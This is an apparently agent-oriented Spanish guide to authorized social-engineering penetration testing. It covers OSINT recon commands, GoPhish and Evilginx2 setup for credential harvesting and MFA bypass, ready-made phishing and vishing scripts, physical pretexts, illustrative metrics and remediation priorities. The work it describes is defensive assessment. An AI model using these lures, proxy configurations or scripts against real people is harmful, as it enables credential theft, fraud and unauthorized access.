---
name: conducting-social-engineering-penetration-test
description: Diseñar y ejecutar una prueba de penetración de ingeniería social combinando el perfilado de objetivos basado en OSINT con campañas de phishing, vishing, smishing y pretexting físico utilizando herramientas como GoPhish, el Social Engineer Toolkit (SET) y Evilginx para medir la resiliencia humana ante ciberataques. Utilizar cuando se esté delimitando o ejecutando una prueba autorizada sobre la superficie de ataque humana y reportar resultados para identificar brechas en capacitación de seguridad.
domain: cybersecurity
subdomain: penetration-testing
tags:
- social-engineering
- phishing
- vishing
- pretexting
- GoPhish
- SET
- OSINT
- security-awareness
- red-team
atlas_techniques:
- AML.T0088
- AML.T0052
nist_ai_rmf:
- GOVERN-6.2
- MAP-5.2
nist_csf:
- ID.RA-01
- ID.RA-06
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1566
- T1598
- T1566.004
- T1204.001
- T1589
mitre_f3:
  tactics:
  - reconnaissance
  - initial-access
  - resource-development
  techniques:
  - id: T1598
    name: Phishing for Information
    tactic: reconnaissance
    source: attack
  - id: T1660
    name: Phishing
    tactic: initial-access
    source: attack
  - id: F1029
    name: Gather Customer Information
    tactic: reconnaissance
    source: f3
  - id: F1032
    name: Impersonate Official
    tactic: initial-access
    source: f3
  - id: T1557
    name: Adversary-in-the-Middle
    tactic: initial-access
    source: attack
  - id: F1020.002
    name: 'Create Fake Materials: Fake Website'
    tactic: resource-development
    source: f3
---

# Realizar Prueba de Penetración de Ingeniería Social

## Visión General

La prueba de penetración de ingeniería social evalúa la superficie de ataque humana de una organización mediante simulaciones controladas de técnicas de engaño del mundo real. Según el DBIR de Verizon 2024, el elemento humano está involucrado en aproximadamente el 68% de todas las brechas, siendo el phishing el vector principal de acceso inicial. Esta habilidad abarca campañas de phishing, vishing (phishing por voz), smishing (phishing por SMS) y pretexting físico utilizando herramientas como GoPhish, el Social Engineer Toolkit (SET) y Evilginx.

## Cuándo Usar

- Cuando se realicen evaluaciones de seguridad que incluyan pruebas de penetración de ingeniería social
- Cuando se sigan procedimientos de respuesta a incidentes relacionados con eventos de seguridad
- Cuando se realicen actividades de prueba o auditoría de seguridad programadas
- Cuando se validen controles de seguridad mediante pruebas prácticas

## Requisitos Previos

- Autorización escrita de alta dirección (CISO/CTO)
- Revisión legal que confirme cumplimiento con leyes locales (CFAA, GDPR, etc.)
- Alcance definido: grupos de empleados objetivo, tipos de ataque, exclusiones
- Servidor GoPhish, dominio para infraestructura de phishing, VPS
- Herramientas de OSINT: Maltego, theHarvester, herramientas de scraping de LinkedIn
- Coordinación con Recursos Humanos y Legal para notificación a empleados tras la prueba

## Fase 1 — OSINT y Perfilado de Objetivos

### Reconocimiento de Empleados

```bash
# Email harvesting
theHarvester -d targetcorp.com -b all -l 500 -f harvester_results

# LinkedIn OSINT (manual + tools)
# Gather: names, roles, departments, email format
# Identify: new hires, IT admins, finance team, executives

# Email format discovery
# Check: first.last@, flast@, firstl@
# Verify with: hunter.io, phonebook.cz, email-checker.net

# Social media OSINT
# Twitter/X: employees posting about work tools/frustrations
# Facebook: corporate event photos, office layout
# GitHub: employee repos with corporate email addresses

# Domain intelligence
dig targetcorp.com MX +short
dig targetcorp.com TXT +short
# Check for SPF, DKIM, DMARC records
# Weak DMARC = easier email spoofing

# Check breach databases (authorized)
# HaveIBeenPwned API for corporate emails
# Identify employees with compromised credentials
```

### Matriz de Selección de Objetivo

| Grupo | Cantidad | Pretexto | Vector de Ataque |
|-------|----------|----------|------------------|
| Finanzas | 15 | Aprobación de factura | Phishing (recolección de credenciales) |
| Soporte IT | 8 | Restablecimiento de contraseña | Vishing |
| Ejecutivos | 5 | Actualización de reunión del consejo | Phishing dirigido |
| Nuevos empleados (< 90 días) | 12 | Formulario de onboarding de RRHH | Phishing (carga útil) |
| Todos los empleados | 200 | Actualización de seguridad IT | Phishing general |

## Fase 2 — Campaña de Phishing

### Configuración de Infraestructura

```bash
# Register lookalike domain
# targetcorp.com -> targetc0rp.com, targetcorp-secure.com, targetcorp.net

# Set up GoPhish server
sudo apt install gophish
# Edit config.json for admin and phishing server ports
gophish

# Configure sending profile in GoPhish
# SMTP server: mail.attackdomain.com
# From: it-security@targetcorp-secure.com
# Headers: proper DKIM/SPF for attack domain

# Create landing page (credential harvesting)
# Clone legitimate login page (Office 365, Okta, etc.)
# GoPhish: Import Site -> https://login.microsoftonline.com
# Enable: Capture Credentials, Capture Passwords
# Redirect to real site after capture

# Set up Evilginx for MFA bypass (authorized testing only)
evilginx2
: config domain attackdomain.com
: config ipv4 <server_ip>
: phishlets hostname o365 login.targetcorp-secure.com
: phishlets enable o365
: lures create o365
: lures get-url 0
```

### Configuración de Campaña en GoPhish

```json
{
  "campaign": {
    "name": "IT Security Update - Q1 2025",
    "template": {
      "name": "Mandatory Security Training",
      "subject": "Action Required: Complete Security Awareness Training by Friday",
      "html": "<html>...[branded email with urgency]...</html>",
      "from": "IT Security Team <security@targetcorp-secure.com>"
    },
    "landing_page": "Office 365 Login Clone",
    "sending_profile": "Phishing SMTP",
    "groups": ["All Employees - Batch 1"],
    "launch_date": "2025-03-10T09:00:00Z",
    "send_by_date": "2025-03-10T12:00:00Z"
  }
}
```

### Plantillas de Correo por Pretexto

**Plantilla 1 — Actualización de Seguridad IT:**
```
Subject: [Action Required] Mandatory Password Reset - Security Incident
From: IT Security <security@targetcorp-secure.com>

Dear {FirstName},

Our security team has detected unauthorized access attempts on our systems.
As a precautionary measure, all employees must reset their passwords immediately.

Please click below to reset your password within the next 24 hours:

[Reset Password Now] -> {phishing_url}

Failure to comply may result in temporary account suspension.

Thank you,
IT Security Team
```

**Plantilla 2 — Factura Financiera:**
```
Subject: Invoice #INV-2025-4821 - Approval Required
From: Accounts Payable <ap@targetcorp-secure.com>

Hi {FirstName},

Please review and approve the attached invoice from our vendor.
Amount: $47,250.00 | Due: March 15, 2025

[View Invoice] -> {phishing_url}

Best regards,
Accounts Payable
```

## Fase 3 — Campaña de Vishing

### Plantilla de Script Telefónico

```
Pretext: IT Help Desk calling about suspicious login

Caller: "Hi, this is [Name] from the IT Help Desk. Am I speaking with [Target Name]?"

[Wait for confirmation]

Caller: "We've detected some unusual login activity on your account from an
unrecognized location. For your protection, I need to verify your identity
before we can investigate further."

Caller: "Can you confirm your employee ID and the email address associated
with your account?"

[Record responses]

Caller: "Thank you. I'm going to send you a verification link to confirm
it's really you. Can you click on it and enter your credentials so we can
secure your account?"

[Send phishing link via email/SMS during call]

Caller: "Great, I can see you've been verified. Your account is now secured.
If you notice any further issues, please call the help desk at [real number]."
```

### Métricas a Seguir en Vishing

| Métrica | Descripción |
|---------|-------------|
| Llamada atendida | El objetivo respondió el teléfono |
| Enganchado | El objetivo continuó la conversación más allá de la pregunta inicial |
| Información revelada | El objetivo proporcionó credenciales, ID de empleado o datos personales |
| Enlace clickeado | El objetivo hizo clic en el enlace de verificación |
| Credenciales ingresadas | El objetivo ingresó credenciales en la página phishing |
| Reportado | El objetivo reportó la llamada a seguridad |

## Fase 4 — Ingeniería Social Física

### Escenarios de Pretexto Físico

```
Scenario 1: Delivery Person
- Arrive with package labeled for executive
- Request access to deliver personally
- Attempt to tailgate through secure doors
- Drop USB drives in common areas

Scenario 2: IT Vendor
- Arrive with vendor badge (printed)
- Claim scheduled maintenance on network closet
- Attempt to access server rooms
- Install rogue wireless AP if access gained

Scenario 3: New Employee
- Arrive claiming first day orientation
- Request temporary badge
- Attempt to access restricted areas
- Photograph sensitive screens/documents

Evidence Collection:
- Body camera (if legally permitted and authorized)
- Photographs of accessed areas
- WiFi probe from rogue AP
- Notes on which doors/checkpoints bypassed
```

## Fase 5 — Métricas y Análisis

### Tablero de Resultados de Campaña

```
Phishing Campaign Results:
├── Emails Sent: 200
├── Emails Delivered: 195 (97.5%)
├── Emails Opened: 142 (72.8%)
├── Links Clicked: 68 (34.9%)
├── Credentials Submitted: 31 (15.9%)
├── MFA Bypassed: 8 (4.1%)  [Evilginx]
├── Reported to SOC: 12 (6.2%)
└── No Action: 53 (27.2%)

Vishing Campaign Results:
├── Calls Made: 23
├── Calls Answered: 18 (78.3%)
├── Engaged in Conversation: 15 (65.2%)
├── Information Disclosed: 9 (39.1%)
├── Credentials Provided: 4 (17.4%)
└── Reported to Security: 2 (8.7%)

Physical Assessment:
├── Tailgating Successful: 3/5 attempts
├── USB Drives Plugged In: 2/10 dropped
├── Restricted Areas Accessed: 2/4 attempted
└── Challenged by Employee: 1 time
```

### Puntuación de Riesgo

| Vector de Ataque | Tasa de Éxito | Nivel de Riesgo | Prioridad |
|------------------|---------------|-----------------|-----------|
| Phishing (recolección de credenciales) | 15.9% | Alto | P1 |
| Vishing (divulgación de información) | 39.1% | Crítico | P1 |
| Tailgating físico | 60% | Alto | P2 |
| USB dejado | 20% | Medio | P3 |
| Phishing dirigido (ejecutivos) | 40% | Crítico | P1 |

## Fase 6 — Informes y Recomendaciones

### Prioridades de Remedición

| Prioridad | Recomendación | Plazo |
|-----------|---------------|-------|
| P1 | Implementar MFA resistente al phishing (FIDO2/WebAuthn) | 30 días |
| P1 | Implementar capacitación de seguridad dirigida | 14 días |
| P1 | Implementar gateway de correo con reescritura de URLs | 30 días |
| P2 | Fortalecer controles físicos de acceso (mantraps, badges de visitantes) | 60 días |
| P2 | Implementar programa de "champions" de seguridad por departamento | 30 días |
| P3 | Implementar política de control de dispositivos USB | 30 días |
| P3 | Establecer botón de reporte de phishing en cliente de correo | 14 días |

## Referencias de Herramientas

| Herramienta | Propósito |
|-------------|-----------|
| GoPhish | Plataforma de gestión de campañas de phishing |
| Evilginx2 | Bypass de MFA mediante proxy inverso de phishing |
| Social Engineer Toolkit (SET) | Marco de ataque de ingeniería social |
| Maltego | Herramienta de OSINT y mapeo de relaciones |
| theHarvester | OSINT para correos electrónicos y dominios |
| King Phisher | Herramienta de campañas de phishing |
| Modlishka | Proxy inverso para interceptación de credenciales |

## Referencias

- GoPhish: https://getgophish.com/
- Evilginx2: https://github.com/kgretzky/evilginx2
- Social Engineer Toolkit: https://github.com/trustedsec/social-engineer-toolkit
- Verizon DBIR: https://www.verizon.com/business/resources/reports/dbir/
- NIST SP 800-61: Guía de Manejo de Incidentes de Seguridad Informática